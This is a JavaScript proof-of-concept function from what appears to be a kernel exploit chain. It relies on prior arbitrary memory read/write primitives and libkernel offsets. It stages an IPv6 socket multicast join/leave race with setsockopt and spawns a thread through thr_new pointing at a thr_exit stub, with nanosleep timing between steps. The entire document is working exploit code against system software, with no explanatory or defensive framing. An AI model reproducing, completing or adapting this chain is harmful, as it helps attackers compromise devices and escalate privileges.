// Isolate thread infrastructure from the infinite loop chain.
// socket/join -> thr_new(start_func = thr_exit stub, stage stack) -> leave.
// No gadget start, no ROP loop, no persistent thread.
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const rq=m(20);w(rq,0x2ff);w(rq+12,0xadde0000);w(rq+16,1);
  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x40),ts=m(0x10);
  w(ts,0);w(ts+8,50000000);
  const p=m(0x68);
  w(p+0x00,b+0x1b6d0);            // thr_exit stub (syscall 431), never returns
  w(p+0x08,0);
  w(p+0x10,st); w(p+0x18,0x400);
  w(p+0x20,tl); w(p+0x28,0);
  w(p+0x30,ct); w(p+0x38,pt);
  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8},{tag:'rq',addr:rq,length:20}];
  return [
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'sk'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,12,rq,20,0],tag:'join'},
    {address:b+0x1d470,args:[p,0x68],tag:'thr'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,13,rq,20,0],tag:'leave'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'sp'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
